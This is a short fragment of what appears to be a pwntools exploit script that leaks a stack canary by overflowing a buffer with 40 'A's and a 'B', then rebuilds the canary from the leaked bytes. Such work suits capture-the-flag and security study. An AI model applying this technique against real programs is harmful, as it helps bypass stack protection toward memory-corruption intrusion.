leak = p.recvuntil(b"\n")[:-1]
# leak[0:40]  = 'A'*40
# leak[40]    = 'B'
# leak[41:48] = canary[1:8]
canary = b"\x00" + leak[41:48]
